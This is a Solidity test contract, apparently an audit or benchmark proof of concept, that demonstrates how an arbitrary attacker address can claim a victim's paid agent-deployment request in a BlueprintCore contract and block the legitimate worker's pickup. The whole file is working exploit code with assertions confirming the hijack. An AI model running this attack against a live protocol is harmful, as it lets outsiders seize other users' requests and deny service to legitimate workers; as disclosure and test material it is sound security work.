// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_446_L07_r1 is ExhibitHarness {
    address constant VICTIM = address(0xB0B);
    address constant WORKER = address(0x4d6585D89F889F29f77fd7Dd71864269BA1B31df);
    address constant ATTACKER = address(0xA11CE0);

    function _setupPayment() private {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);
        mockToken.mint(VICTIM, 1000e18);
        vm.prank(VICTIM);
        mockToken.approve(address(blueprint), type(uint256).max);
    }

    function _createRequest(bytes32 pid) private returns (bytes32 req) {
        vm.prank(VICTIM);
        req = blueprint.createAgentWithToken(
            pid, "base64Proposal", address(0), "https://server", address(mockToken)
        );
    }

    function exploit() internal override {
        _victim(VICTIM);
        _attacker(ATTACKER);
        _protocol(address(blueprint));
        _impact("token_decimals", 18);
        _impact("cond_front_run", 1);

        _setupPayment();

        // Legitimate pickup that must succeed before the attack.
        bytes32 pidA = keccak256("projectA");
        bytes32 reqA = _createRequest(pidA);
        vm.prank(WORKER);
        bool okBefore = _probe(
            "workerPickup",
            address(blueprint),
            abi.encodeCall(BlueprintCore.submitDeploymentRequest, (pidA, reqA))
        );
        assertTrue(okBefore, "legit worker pickup should succeed before attack");

        // High-cost request B, still Issued (no worker assigned).
        bytes32 pidB = keccak256("projectB");
        bytes32 reqB = _createRequest(pidB);

        // Attacker hijacks the issued request.
        vm.prank(ATTACKER);
        blueprint.submitDeploymentRequest(pidB, reqB);

        (BlueprintCore.Status st, address w) = blueprint.requestDeploymentStatus(reqB);
        assertEq(w, ATTACKER, "attacker should be recorded as deploy worker");
        assertEq(uint256(st), uint256(BlueprintCore.Status.Pickup), "status should be Pickup");

        // Fresh legitimate pickup on B must now revert.
        vm.prank(WORKER);
        bool okAfter = _probe(
            "workerPickup",
            address(blueprint),
            abi.encodeCall(BlueprintCore.submitDeploymentRequest, (pidB, reqB))
        );
        assertFalse(okAfter, "legit worker pickup should revert after hijack");
    }
}
